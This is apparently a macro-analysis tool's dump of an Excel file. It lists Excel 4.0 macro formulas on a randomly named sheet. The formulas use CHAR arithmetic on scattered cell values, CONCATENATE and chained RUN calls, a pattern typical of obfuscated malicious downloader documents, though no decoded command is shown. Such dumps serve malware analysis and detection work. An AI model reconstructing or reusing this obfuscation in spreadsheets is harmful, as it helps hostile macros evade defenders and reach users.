' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 002a      2 PRINTHEADERS : Print Row/Column Labels
' 002a      2 PRINTHEADERS : Print Row/Column Labels
' 002a      2 PRINTHEADERS : Print Row/Column Labels
' 002a      2 PRINTHEADERS : Print Row/Column Labels
' 002a      2 PRINTHEADERS : Print Row/Column Labels
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 002a      2 PRINTHEADERS : Print Row/Column Labels
' 002a      2 PRINTHEADERS : Print Row/Column Labels
' Sheet,Reference,Formula,Value
' SOCWNEScLLxkLhtJ,FZ8,CHAR(IH1268-63),""
' SOCWNEScLLxkLhtJ,FA10,RUN(CW1860),""
' SOCWNEScLLxkLhtJ,HL10,CHAR(I1254-545),""
' SOCWNEScLLxkLhtJ,EH11,RUN(CL779),""
' SOCWNEScLLxkLhtJ,HL11,RUN(HL1598),""
' SOCWNEScLLxkLhtJ,HU24,CHAR(DK1219-500),""
' SOCWNEScLLxkLhtJ,GW29,CHAR(JK781-617),""
' SOCWNEScLLxkLhtJ,BI33,RUN(DI1284),""
' SOCWNEScLLxkLhtJ,GD35,"",91.00000000000000000000
' SOCWNEScLLxkLhtJ,CM37,RUN(CI1830),""
' SOCWNEScLLxkLhtJ,CO39,CHAR(GB361-500),""
' SOCWNEScLLxkLhtJ,FT41,"",36.00000000000000000000
' SOCWNEScLLxkLhtJ,CY48,CHAR(BA1956-63),""
' SOCWNEScLLxkLhtJ,IP53,RUN(DV1024),""
' SOCWNEScLLxkLhtJ,CB54,EN822,""
' SOCWNEScLLxkLhtJ,BO62,"",592.00000000000000000000
' SOCWNEScLLxkLhtJ,HH62,"",597.00000000000000000000
' SOCWNEScLLxkLhtJ,GC63,"",644.00000000000000000000
' SOCWNEScLLxkLhtJ,W69,"",41.00000000000000000000
' SOCWNEScLLxkLhtJ,DK72,"",64.00000000000000000000
' SOCWNEScLLxkLhtJ,GD77,"",654.00000000000000000000
' SOCWNEScLLxkLhtJ,EB78,"",57.00000000000000000000
' SOCWNEScLLxkLhtJ,IL78,CHAR(DJ675-500),""
' SOCWNEScLLxkLhtJ,FD80,"",35.00000000000000000000
' SOCWNEScLLxkLhtJ,FA82,CHAR(DX1351-500),""
' SOCWNEScLLxkLhtJ,EA83,"",721.00000000000000000000
' SOCWNEScLLxkLhtJ,CK87,RUN(N1937),""
' SOCWNEScLLxkLhtJ,IY98,"",39.00000000000000000000
' SOCWNEScLLxkLhtJ,BC99,"",565.00000000000000000000
' SOCWNEScLLxkLhtJ,IH108,"",141.00000000000000000000
' SOCWNEScLLxkLhtJ,IS108,"",170.00000000000000000000
' SOCWNEScLLxkLhtJ,IW115,"",629.00000000000000000000
' SOCWNEScLLxkLhtJ,GK117,CHAR(BF1571-63),""
' SOCWNEScLLxkLhtJ,EU118,"",73.00000000000000000000
' SOCWNEScLLxkLhtJ,HA119,"",173.00000000000000000000
' SOCWNEScLLxkLhtJ,DP124,"",625.00000000000000000000
' SOCWNEScLLxkLhtJ,E127,"",55.00000000000000000000
' SOCWNEScLLxkLhtJ,DP127,CHAR(BC147-500),""
' SOCWNEScLLxkLhtJ,FY133,"",30.00000000000000000000
' SOCWNEScLLxkLhtJ,DA144,"",52.00000000000000000000
' SOCWNEScLLxkLhtJ,GQ144,"",643.00000000000000000000
' SOCWNEScLLxkLhtJ,GW144,RUN(JG1623),""
' SOCWNEScLLxkLhtJ,BC147,"",608.00000000000000000000
' SOCWNEScLLxkLhtJ,EZ156,"",9.00000000000000000000
' SOCWNEScLLxkLhtJ,GX159,"",109.00000000000000000000
' SOCWNEScLLxkLhtJ,EI165,"",59.00000000000000000000
' SOCWNEScLLxkLhtJ,FT165,CHAR(GT603-617),""
' SOCWNEScLLxkLhtJ,BC168,"",92.00000000000000000000
' SOCWNEScLLxkLhtJ,EH170,CHAR(HT179-545),""
' SOCWNEScLLxkLhtJ,EH171,RUN(Z1984),""
' SOCWNEScLLxkLhtJ,IM171,"",44.00000000000000000000
' SOCWNEScLLxkLhtJ,HM173,"",37.00000000000000000000
' SOCWNEScLLxkLhtJ,JN177,"",584.00000000000000000000
' SOCWNEScLLxkLhtJ,HT179,"",663.00000000000000000000
' SOCWNEScLLxkLhtJ,HT180,"",93.00000000000000000000
' SOCWNEScLLxkLhtJ,HK181,RUN(IS214),""
' SOCWNEScLLxkLhtJ,BV187,"",21.00000000000000000000
' SOCWNEScLLxkLhtJ,FD188,CHAR(FW1814-63),""
' SOCWNEScLLxkLhtJ,GY190,"",668.00000000000000000000
' SOCWNEScLLxkLhtJ,BT202,"",4.00000000000000000000
' SOCWNEScLLxkLhtJ,GD203,"",5.00000000000000000000
' SOCWNEScLLxkLhtJ,HE207,CHAR(BV1812-500),""
' SOCWNEScLLxkLhtJ,JA208,"",605.00000000000000000000
' SOCWNEScLLxkLhtJ,HL209,"",610.00000000000000000000
' SOCWNEScLLxkLhtJ,BP211,"",38.00000000000000000000
' SOCWNEScLLxkLhtJ,IS214,RUN(BJ703),""
' SOCWNEScLLxkLhtJ,GL219,"",579.00000000000000000000
' SOCWNEScLLxkLhtJ,IO223,"",4.00000000000000000000
' SOCWNEScLLxkLhtJ,DW224,CHAR(BE426-500),""
' SOCWNEScLLxkLhtJ,DI231,"",592.00000000000000000000
' SOCWNEScLLxkLhtJ,CJ238,"",183.00000000000000000000
' SOCWNEScLLxkLhtJ,IY245,RUN(GB650),""
' SOCWNEScLLxkLhtJ,CF248,CHAR(IT1696-545),""
' SOCWNEScLLxkLhtJ,CF249,RUN(J1286),""
' SOCWNEScLLxkLhtJ,GN249,RUN(DZ549),""
' SOCWNEScLLxkLhtJ,GO250,CHAR(JA208-500),""
' SOCWNEScLLxkLhtJ,IZ253,CHAR(BJ883-617),""
' SOCWNEScLLxkLhtJ,F257,"",618.00000000000000000000
' SOCWNEScLLxkLhtJ,DJ264,"",36.00000000000000000000
' SOCWNEScLLxkLhtJ,FK266,CHAR(GR1614-545),""
' SOCWNEScLLxkLhtJ,FK267,RUN(FE1306),""
' SOCWNEScLLxkLhtJ,EC268,"",18.00000000000000000000
' SOCWNEScLLxkLhtJ,CL276,CHAR(JC1105-545),""
' SOCWNEScLLxkLhtJ,FH276,"",34.00000000000000000000
' SOCWNEScLLxkLhtJ,CL277,RUN(BN1515),""
' SOCWNEScLLxkLhtJ,HO277,"",93.00000000000000000000
' SOCWNEScLLxkLhtJ,BB285,"",727.00000000000000000000
' SOCWNEScLLxkLhtJ,CY285,"",592.00000000000000000000
' SOCWNEScLLxkLhtJ,JB286,CHAR(BS635-545),""
' SOCWNEScLLxkLhtJ,JB287,RUN(IB1606),""
' SOCWNEScLLxkLhtJ,GV293,"",59.00000000000000000000
' SOCWNEScLLxkLhtJ,GH296,RUN(GW899),""
' SOCWNEScLLxkLhtJ,DJ303,CHAR(IB346-545),""
' SOCWNEScLLxkLhtJ,DJ304,RUN(FT1952),""
' SOCWNEScLLxkLhtJ,BK306,CHAR(P1654-617),""
' SOCWNEScLLxkLhtJ,C307,"",646.00000000000000000000
' SOCWNEScLLxkLhtJ,BA307,CHAR(DE920-500),""
' SOCWNEScLLxkLhtJ,JL321,"",29.00000000000000000000
' SOCWNEScLLxkLhtJ,CV324,"",2.00000000000000000000
' SOCWNEScLLxkLhtJ,FD325,"",635.00000000000000000000
' SOCWNEScLLxkLhtJ,FN325,"",48.00000000000000000000
' SOCWNEScLLxkLhtJ,M328,RUN(HZ937),""
' SOCWNEScLLxkLhtJ,Q328,"",95.00000000000000000000
' SOCWNEScLLxkLhtJ,DM331,"",55.00000000000000000000
' SOCWNEScLLxkLhtJ,GU333,"",92.00000000000000000000
' SOCWNEScLLxkLhtJ,B334,RUN(BN828),""
' SOCWNEScLLxkLhtJ,BJ334,"",19.00000000000000000000
' SOCWNEScLLxkLhtJ,DL340,CHAR(FD325-545),""
' SOCWNEScLLxkLhtJ,DL341,RUN(IC436),""
' SOCWNEScLLxkLhtJ,DM343,"",82.00000000000000000000
' SOCWNEScLLxkLhtJ,II344,CHAR(DI231-545),""
' SOCWNEScLLxkLhtJ,GP345,"",86.00000000000000000000
' SOCWNEScLLxkLhtJ,II345,RUN(BZ581),""
' SOCWNEScLLxkLhtJ,IB346,"",650.00000000000000000000
' SOCWNEScLLxkLhtJ,IX347,"",725.00000000000000000000
' SOCWNEScLLxkLhtJ,GJ349,"",644.00000000000000000000
' SOCWNEScLLxkLhtJ,HQ352,RUN(E1997),""
' SOCWNEScLLxkLhtJ,W355,"",69.00000000000000000000
' SOCWNEScLLxkLhtJ,DP358,"CONCATENATE(GW29,IA1290,DN1644,DQ1261,HK1504,FY1024,DL1863,IZ253)",""
' SOCWNEScLLxkLhtJ,JF360,"",601.00000000000000000000
' SOCWNEScLLxkLhtJ,GB361,"",597.00000000000000000000
' SOCWNEScLLxkLhtJ,CH368,"",80.00000000000000000000
' SOCWNEScLLxkLhtJ,BY369,"",26.00000000000000000000
' SOCWNEScLLxkLhtJ,BB372,"",93.00000000000000000000
' SOCWNEScLLxkLhtJ,CZ376,CHAR(IS651-63),""
' SOCWNEScLLxkLhtJ,HL377,"",718.00000000000000000000
' SOCWNEScLLxkLhtJ,CR378,"",2.00000000000000000000
' SOCWNEScLLxkLhtJ,HR383,"",644.00000000000000000000
' SOCWNEScLLxkLhtJ,EW389,"",663.00000000000000000000
' SOCWNEScLLxkLhtJ,HP393,"",51.00000000000000000000
' SOCWNEScLLxkLhtJ,EC394,RUN(DX504),""
' SOCWNEScLLxkLhtJ,F396,"CONCATENATE(CF248,J1286,ID1151,IQ1115,B743,HV1759,JA688,DH1344,BW916,IU902,GG1122,FD505,GY531,C1912,FX1159,FA1255,DB1863,EH170,Z1984,JD739,GR566,BO836,DV963,CL1005)",""
' SOCWNEScLLxkLhtJ,CA397,CHAR(GH890-545),""
' SOCWNEScLLxkLhtJ,CA398,RUN(HP636),""
' SOCWNEScLLxkLhtJ,CT400,"",42.00000000000000000000
' SOCWNEScLLxkLhtJ,FF403,RUN(BW583),""
' SOCWNEScLLxkLhtJ,IR412,RUN(FR1525),""
' SOCWNEScLLxkLhtJ,DG413,"",28.00000000000000000000
' SOCWNEScLLxkLhtJ,BE426,"",614.00000000000000000000
' SOCWNEScLLxkLhtJ,BY426,RUN(DK871),""
' SOCWNEScLLxkLhtJ,JM426,"",82.00000000000000000000
' SOCWNEScLLxkLhtJ,JA427,RUN(FX704),""
' SOCWNEScLLxkLhtJ,EV431,RUN(ED462),""
' SOCWNEScLLxkLhtJ,IC436,CHAR(CJ549-545),""
' SOCWNEScLLxkLhtJ,IC437,RUN(CA397),""
' SOCWNEScLLxkLhtJ,IP439,CHAR(IL914-545),""
' SOCWNEScLLxkLhtJ,FL440,"",24.00000000000000000000
' SOCWNEScLLxkLhtJ,IP440,RUN(FF814),""
' SOCWNEScLLxkLhtJ,GS441,"",169.00000000000000000000
' SOCWNEScLLxkLhtJ,GR443,RUN(GY480),""
' SOCWNEScLLxkLhtJ,CY444,"",92.00000000000000000000
' SOCWNEScLLxkLhtJ,FT447,"",718.00000000000000000000
' SOCWNEScLLxkLhtJ,IU447,"",88.00000000000000000000
' SOCWNEScLLxkLhtJ,GT452,"",68.00000000000000000000
' SOCWNEScLLxkLhtJ,DJ460,RUN(IY245),""
' SOCWNEScLLxkLhtJ,ED462,RUN(O1625),""
' SOCWNEScLLxkLhtJ,BF463,"",9.00000000000000000000
' SOCWNEScLLxkLhtJ,DF463,RUN(EC394),""
' SOCWNEScLLxkLhtJ,GA465,RUN(GH1915),""
' SOCWNEScLLxkLhtJ,W466,"",176.00000000000000000000
' SOCWNEScLLxkLhtJ,DM475,"",82.00000000000000000000
' SOCWNEScLLxkLhtJ,GL478,CHAR(EB1477-617),""
' SOCWNEScLLxkLhtJ,BE480,CHAR(FM1451-500),""
' SOCWNEScLLxkLhtJ,GY480,RUN(CW1279),""
' SOCWNEScLLxkLhtJ,IN480,"",145.00000000000000000000
' SOCWNEScLLxkLhtJ,CE485,CHAR(GZ1952-617),""
' SOCWNEScLLxkLhtJ,BY487,CHAR(U729-500),""
' SOCWNEScLLxkLhtJ,HZ491,CHAR(GX159-63),""
' SOCWNEScLLxkLhtJ,FJ495,RUN(FO1687),""
' SOCWNEScLLxkLhtJ,IL499,"",30.00000000000000000000
' SOCWNEScLLxkLhtJ,DX504,RUN(CF1113),""
' SOCWNEScLLxkLhtJ,FD505,CHAR(HM1009-545),""
' SOCWNEScLLxkLhtJ,EX506,CHAR(JA1303-500),""
' SOCWNEScLLxkLhtJ,FD506,RUN(GY531),""
' SOCWNEScLLxkLhtJ,DS517,RUN(IN1152),""
' SOCWNEScLLxkLhtJ,ER523,CHAR(GI750-63),""
' SOCWNEScLLxkLhtJ,JD523,RUN(FD1660),""
' SOCWNEScLLxkLhtJ,CE531,"",628.00000000000000000000
' SOCWNEScLLxkLhtJ,GY531,CHAR(HR383-545),""
' SOCWNEScLLxkLhtJ,GY532,RUN(C1912),""
' SOCWNEScLLxkLhtJ,GB535,RUN(GU1236),""
' SOCWNEScLLxkLhtJ,IM536,"",65.00000000000000000000
' SOCWNEScLLxkLhtJ,BR541,"",61.00000000000000000000
' SOCWNEScLLxkLhtJ,HU541,"",659.00000000000000000000
' SOCWNEScLLxkLhtJ,EK542,"",69.00000000000000000000
' SOCWNEScLLxkLhtJ,CJ549,"",618.00000000000000000000
' SOCWNEScLLxkLhtJ,DZ549,RUN(GE877),""
' SOCWNEScLLxkLhtJ,DJ554,RUN(DJ460),""
' SOCWNEScLLxkLhtJ,CP557,"",38.00000000000000000000
' SOCWNEScLLxkLhtJ,HS559,"",99.00000000000000000000
' SOCWNEScLLxkLhtJ,DU561,CHAR(GT1991-617),""
' SOCWNEScLLxkLhtJ,IR563,"",136.00000000000000000000
' SOCWNEScLLxkLhtJ,CE564,CHAR(A1551-500),""
' SOCWNEScLLxkLhtJ,JG564,"",651.00000000000000000000
' SOCWNEScLLxkLhtJ,GR566,CHAR(IR826-545),""
' SOCWNEScLLxkLhtJ,GR567,RUN(BO836),""
' SOCWNEScLLxkLhtJ,BK568,RUN(JA427),""
' SOCWNEScLLxkLhtJ,JM570,CHAR(IX347-617),""
' SOCWNEScLLxkLhtJ,FR573,CHAR(D1824-617),""
' SOCWNEScLLxkLhtJ,FR577,"",657.00000000000000000000
' SOCWNEScLLxkLhtJ,HD579,CHAR(GP1679-617),""
' SOCWNEScLLxkLhtJ,BZ581,CHAR(F257-545),""
' SOCWNEScLLxkLhtJ,BZ582,RUN(GC1360),""
' SOCWNEScLLxkLhtJ,GJ582,"",73.00000000000000000000
' SOCWNEScLLxkLhtJ,BW583,RUN(IX1412),""
' SOCWNEScLLxkLhtJ,CK596,"",61.00000000000000000000
' SOCWNEScLLxkLhtJ,BF599,"",15.00000000000000000000
' SOCWNEScLLxkLhtJ,GT603,"",702.00000000000000000000
' SOCWNEScLLxkLhtJ,BM605,CHAR(CD1715-63),""
' SOCWNEScLLxkLhtJ,IX606,CHAR(DK757-63),""
' SOCWNEScLLxkLhtJ,JL621,"",97.00000000000000000000
' SOCWNEScLLxkLhtJ,JI633,"",71.00000000000000000000
' SOCWNEScLLxkLhtJ,DP634,"",612.00000000000000000000
' SOCWNEScLLxkLhtJ,BS635,"",610.00000000000000000000
' SOCWNEScLLxkLhtJ,HP636,CHAR(JG564-545),""
' SOCWNEScLLxkLhtJ,DK637,RUN(BP1126),""
' SOCWNEScLLxkLhtJ,HP637,RUN(GF1833),""
' SOCWNEScLLxkLhtJ,GA643,RUN(FF403),""
' SOCWNEScLLxkLhtJ,GB650,RUN(GM1566),""
' SOCWNEScLLxkLhtJ,IS651,"",142.00000000000000000000
' SOCWNEScLLxkLhtJ,IG654,CHAR(GG1119-500),""
' SOCWNEScLLxkLhtJ,DI655,"",86.00000000000000000000
' SOCWNEScLLxkLhtJ,CU660,"",20.00000000000000000000
' SOCWNEScLLxkLhtJ,EY661,"",152.00000000000000000000
' SOCWNEScLLxkLhtJ,GY668,"CONCATENATE(GR1805,FK266,FE1306,BK1044,HL10,HL1598,M1100,GB1377,DJ303,FT1952,CL276,BN1515,EB881,EQ1792,BM1139,IP439,FF814,II344,BZ581,GC1360,JB286,IB1606,HO1199,DL340,IC436,CA397,HP636,GF1833,JI1878)",""
' SOCWNEScLLxkLhtJ,DP670,RUN(EL1047),""
' SOCWNEScLLxkLhtJ,DJ675,"",608.00000000000000000000
' SOCWNEScLLxkLhtJ,HY677,"",98.00000000000000000000
' SOCWNEScLLxkLhtJ,IX677,CONCATENATE(HC1006),""
' SOCWNEScLLxkLhtJ,JA688,CHAR(CE531-545),""
' SOCWNEScLLxkLhtJ,JA689,RUN(DH1344),""
' SOCWNEScLLxkLhtJ,JJ689,"",610.00000000000000000000
' SOCWNEScLLxkLhtJ,DY691,CONCATENATE(BL771),""
' SOCWNEScLLxkLhtJ,CE695,"",72.00000000000000000000
' SOCWNEScLLxkLhtJ,DK699,"",161.00000000000000000000
' SOCWNEScLLxkLhtJ,CP702,RUN(HK181),""
' SOCWNEScLLxkLhtJ,HD702,CHAR(G1772-63),""
' SOCWNEScLLxkLhtJ,BJ703,RUN(HJ1953),""
' SOCWNEScLLxkLhtJ,FX704,RUN(BP1045),""
' SOCWNEScLLxkLhtJ,HC707,RUN(FM899),""
' SOCWNEScLLxkLhtJ,BA714,"",1.00000000000000000000
' SOCWNEScLLxkLhtJ,BM717,CHAR(IM943-63),""
' SOCWNEScLLxkLhtJ,DF719,"",89.00000000000000000000
' SOCWNEScLLxkLhtJ,EI719,"",600.00000000000000000000
' SOCWNEScLLxkLhtJ,I728,"CONCATENATE(HU1175,DY691)",""
' SOCWNEScLLxkLhtJ,U729,"",569.00000000000000000000
' SOCWNEScLLxkLhtJ,JC730,CHAR(CD1639-500),""
' SOCWNEScLLxkLhtJ,DW734,"",97.00000000000000000000
' SOCWNEScLLxkLhtJ,JD739,CHAR(GX1135-545),""
' SOCWNEScLLxkLhtJ,FK740,RUN(EW1335),""
' SOCWNEScLLxkLhtJ,JD740,RUN(GR566),""
' SOCWNEScLLxkLhtJ,B743,CHAR(IW115-545),""
' SOCWNEScLLxkLhtJ,B744,RUN(HV1759),""
' SOCWNEScLLxkLhtJ,FO745,CHAR(IH108-63),""
' SOCWNEScLLxkLhtJ,GI750,"",137.00000000000000000000
' SOCWNEScLLxkLhtJ,EJ751,RUN(P1730),""
' SOCWNEScLLxkLhtJ,ES751,"",576.00000000000000000000
' SOCWNEScLLxkLhtJ,GS751,CONCATENATE(IA1860),""
' SOCWNEScLLxkLhtJ,DK757,"",155.00000000000000000000
' SOCWNEScLLxkLhtJ,JJ760,CHAR(DP634-500),""
' SOCWNEScLLxkLhtJ,CH763,"",2.00000000000000000000
' SOCWNEScLLxkLhtJ,JN765,CHAR(EO949-63),""
' SOCWNEScLLxkLhtJ,ID767,"",43.00000000000000000000
' SOCWNEScLLxkLhtJ,HA770,CONCATENATE(BW933),""
' SOCWNEScLLxkLhtJ,HB770,RUN(HQ352),""
' SOCWNEScLLxkLhtJ,BL771,CHAR(EL1502-63),""
' SOCWNEScLLxkLhtJ,CX774,RUN(EV431),""
' SOCWNEScLLxkLhtJ,FG776,"",130.00000000000000000000
' SOCWNEScLLxkLhtJ,M779,"",650.00000000000000000000
' SOCWNEScLLxkLhtJ,BK779,"",654.00000000000000000000
' SOCWNEScLLxkLhtJ,CL779,RUN(FJ495),""
' SOCWNEScLLxkLhtJ,JK781,"",692.00000000000000000000
' SOCWNEScLLxkLhtJ,JD784,CHAR(FX1576-500),""
' SOCWNEScLLxkLhtJ,N785,"",646.00000000000000000000
' SOCWNEScLLxkLhtJ,W787,RUN(CK1814),""
' SOCWNEScLLxkLhtJ,EA789,"",30.00000000000000000000
' SOCWNEScLLxkLhtJ,BJ790,RUN(DP1867),""
' SOCWNEScLLxkLhtJ,DA796,"",148.00000000000000000000
' SOCWNEScLLxkLhtJ,EY798,CHAR(CR1912-500),""
' SOCWNEScLLxkLhtJ,JC799,"",0.00000000000000000000
' SOCWNEScLLxkLhtJ,K801,"",89.00000000000000000000
' SOCWNEScLLxkLhtJ,CA806,"",4.00000000000000000000
' SOCWNEScLLxkLhtJ,GK809,"",28.00000000000000000000
' SOCWNEScLLxkLhtJ,FF814,CHAR(GD77-545),""
' SOCWNEScLLxkLhtJ,FF815,RUN(II344),""
' SOCWNEScLLxkLhtJ,E819,RUN(JJ1869),""
' SOCWNEScLLxkLhtJ,EN822,"CONCATENATE(GY668,F396)",""
' SOCWNEScLLxkLhtJ,HJ822,RUN(IP53),""
' SOCWNEScLLxkLhtJ,IR826,"",591.00000000000000000000
' SOCWNEScLLxkLhtJ,BN828,RUN(DZ1597),""
' SOCWNEScLLxkLhtJ,BD833,"CONCATENATE(BK306,HN1461,BV1738,JM570,GL478,T1582,DV834)",""
' SOCWNEScLLxkLhtJ,DV834,CHAR(DN1841-617),""
' SOCWNEScLLxkLhtJ,BO836,CHAR(DJ961-545),""
' SOCWNEScLLxkLhtJ,CC836,CHAR(HL209-500),""
' SOCWNEScLLxkLhtJ,DR836,"",37.00000000000000000000
' SOCWNEScLLxkLhtJ,BO837,RUN(DV963),""
' SOCWNEScLLxkLhtJ,BB844,RUN(GH296),""
' SOCWNEScLLxkLhtJ,GP845,"",69.00000000000000000000
' SOCWNEScLLxkLhtJ,CZ846,"",42.00000000000000000000
' SOCWNEScLLxkLhtJ,DK871,RUN(CK1876),""
' SOCWNEScLLxkLhtJ,EK874,"",8.00000000000000000000
' SOCWNEScLLxkLhtJ,GE877,RUN(FA10),""
' SOCWNEScLLxkLhtJ,IQ877,CHAR(IE1547-63),""
' SOCWNEScLLxkLhtJ,EB881,CHAR(FH1696-545),""
' SOCWNEScLLxkLhtJ,EB882,RUN(EQ1792),""
' SOCWNEScLLxkLhtJ,BJ883,"",667.00000000000000000000
' SOCWNEScLLxkLhtJ,GH890,"",619.00000000000000000000
' SOCWNEScLLxkLhtJ,FN893,RUN(HJ822),""
' SOCWNEScLLxkLhtJ,FM899,RUN(GN980),""
' SOCWNEScLLxkLhtJ,GW899,RUN(X1980),""
' SOCWNEScLLxkLhtJ,IU902,CHAR(CY285-545),""
' SOCWNEScLLxkLhtJ,IU903,RUN(GG1122),""
' SOCWNEScLLxkLhtJ,HD905,"",617.00000000000000000000
' SOCWNEScLLxkLhtJ,HG910,CHAR(IN480-63),""
' SOCWNEScLLxkLhtJ,BQ914,"",718.00000000000000000000
' SOCWNEScLLxkLhtJ,IL914,"",656.00000000000000000000
' SOCWNEScLLxkLhtJ,BW916,CHAR(C1118-545),""
' SOCWNEScLLxkLhtJ,ED916,"",9.00000000000000000000
' SOCWNEScLLxkLhtJ,BW917,RUN(IU902),""
' SOCWNEScLLxkLhtJ,T918,"",67.00000000000000000000
' SOCWNEScLLxkLhtJ,DE920,"",565.00000000000000000000
' SOCWNEScLLxkLhtJ,HA921,"",14.00000000000000000000
' SOCWNEScLLxkLhtJ,EA925,"",614.00000000000000000000
' SOCWNEScLLxkLhtJ,HM927,"",661.00000000000000000000
' SOCWNEScLLxkLhtJ,FP929,"",64.00000000000000000000
' SOCWNEScLLxkLhtJ,CY930,"",68.00000000000000000000
' SOCWNEScLLxkLhtJ,DX930,CHAR(JN177-500),""
' SOCWNEScLLxkLhtJ,BW933,"CONCATENATE(DH1263,D1419,JD784,CO39,EO1580,IG654,FA82,GO250,DW224,HA1640,EJ1000,CU1586,BT1806,W1781,HV1617,EO979)",""
' SOCWNEScLLxkLhtJ,HZ937,RUN(HV1333),""
' SOCWNEScLLxkLhtJ,IX938,RUN(CM37),""
' SOCWNEScLLxkLhtJ,FU939,"",155.00000000000000000000
' SOCWNEScLLxkLhtJ,DW942,CHAR(FG776-63),""
' SOCWNEScLLxkLhtJ,IM943,"",149.00000000000000000000
' SOCWNEScLLxkLhtJ,EO949,"",164.00000000000000000000
' SOCWNEScLLxkLhtJ,X951,RUN(M328),""
' SOCWNEScLLxkLhtJ,GI960,CONCATENATE(ID1280),""
' SOCWNEScLLxkLhtJ,DJ961,"",646.00000000000000000000
' SOCWNEScLLxkLhtJ,DV963,CHAR(CV1126-545),""
' SOCWNEScLLxkLhtJ,GP963,"",89.00000000000000000000
' SOCWNEScLLxkLhtJ,DV964,RUN(CL1005),""
' SOCWNEScLLxkLhtJ,HM964,"",98.00000000000000000000
' SOCWNEScLLxkLhtJ,EO979,CHAR(BC99-500),""
' SOCWNEScLLxkLhtJ,GN980,RUN(JD523),""
' SOCWNEScLLxkLhtJ,CG987,CONCATENATE(BD833),""
' SOCWNEScLLxkLhtJ,CL994,"",92.00000000000000000000
' SOCWNEScLLxkLhtJ,IU994,"",601.00000000000000000000
' SOCWNEScLLxkLhtJ,R998,CONCATENATE(DP358),""
' SOCWNEScLLxkLhtJ,EJ1000,CHAR(HL1013-500),""
' SOCWNEScLLxkLhtJ,CL1005,RUN(EW1337),""
' SOCWNEScLLxkLhtJ,CL1006,RUN(JJ1078),""
' SOCWNEScLLxkLhtJ,HC1006,"CONCATENATE(FT165,DU561,DK1057,CE485,FR573,HD579)",""
' SOCWNEScLLxkLhtJ,IV1006,"",621.00000000000000000000
' SOCWNEScLLxkLhtJ,HM1009,"",665.00000000000000000000
' SOCWNEScLLxkLhtJ,HL1013,"",599.00000000000000000000
' SOCWNEScLLxkLhtJ,FZ1019,"",54.00000000000000000000
' SOCWNEScLLxkLhtJ,DQ1022,"",653.00000000000000000000
' SOCWNEScLLxkLhtJ,DV1024,RUN(IS1936),""
' SOCWNEScLLxkLhtJ,FY1024,CHAR(HD1231-617),""
' SOCWNEScLLxkLhtJ,EO1028,"",138.00000000000000000000
' SOCWNEScLLxkLhtJ,IY1028,CHAR(JJ689-500),""
' SOCWNEScLLxkLhtJ,BM1032,CHAR(Q1159-500),""
' SOCWNEScLLxkLhtJ,HC1034,"",91.00000000000000000000
' SOCWNEScLLxkLhtJ,DL1043,CHAR(W466-63),""
' SOCWNEScLLxkLhtJ,BK1044,CHAR(FR577-545),""
' SOCWNEScLLxkLhtJ,BK1045,RUN(HL10),""
' SOCWNEScLLxkLhtJ,BP1045,RUN(CV1741),""
' SOCWNEScLLxkLhtJ,GJ1046,"",65.00000000000000000000
' SOCWNEScLLxkLhtJ,EL1047,RUN(B334),""
' SOCWNEScLLxkLhtJ,BO1048,"",1.00000000000000000000
' SOCWNEScLLxkLhtJ,FT1053,"",41.00000000000000000000
' SOCWNEScLLxkLhtJ,GU1053,RUN(DS1849),""
' SOCWNEScLLxkLhtJ,HD1055,"",6.00000000000000000000
' SOCWNEScLLxkLhtJ,DK1057,CHAR(JO1727-617),""
' SOCWNEScLLxkLhtJ,HS1058,"",44.00000000000000000000
' SOCWNEScLLxkLhtJ,GN1059,"",18.00000000000000000000
' SOCWNEScLLxkLhtJ,HQ1069,RUN(DS517),""
' SOCWNEScLLxkLhtJ,D1072,RUN(GW144),""
' SOCWNEScLLxkLhtJ,DV1074,CHAR(IU994-500),""
' SOCWNEScLLxkLhtJ,FP1074,"",95.00000000000000000000
' SOCWNEScLLxkLhtJ,Y1082,"",36.00000000000000000000
' SOCWNEScLLxkLhtJ,FN1089,"",47.00000000000000000000
' SOCWNEScLLxkLhtJ,HC1089,RUN(BV1696),""
' SOCWNEScLLxkLhtJ,HV1099,"",81.00000000000000000000
' SOCWNEScLLxkLhtJ,M1100,CHAR(BR1789-545),""
' SOCWNEScLLxkLhtJ,M1101,RUN(GB1377),""
' SOCWNEScLLxkLhtJ,JC1105,"",642.00000000000000000000
' SOCWNEScLLxkLhtJ,FU1106,"",99.00000000000000000000
' SOCWNEScLLxkLhtJ,IG1112,"",64.00000000000000000000
' SOCWNEScLLxkLhtJ,CF1113,RUN(CK87),""
' SOCWNEScLLxkLhtJ,IQ1115,CHAR(BL1155-545),""
' SOCWNEScLLxkLhtJ,IN1116,CHAR(DA796-63),""
' SOCWNEScLLxkLhtJ,IQ1116,RUN(B743),""
' SOCWNEScLLxkLhtJ,GU1117,RUN(GH1427),""
' SOCWNEScLLxkLhtJ,C1118,"",622.00000000000000000000
' SOCWNEScLLxkLhtJ,GG1119,"",601.00000000000000000000
' SOCWNEScLLxkLhtJ,JM1120,"",620.00000000000000000000
' SOCWNEScLLxkLhtJ,GG1122,CHAR(M779-545),""
' SOCWNEScLLxkLhtJ,GG1123,RUN(FD505),""
' SOCWNEScLLxkLhtJ,E1125,"",80.00000000000000000000
' SOCWNEScLLxkLhtJ,BP1126,RUN(W787),""
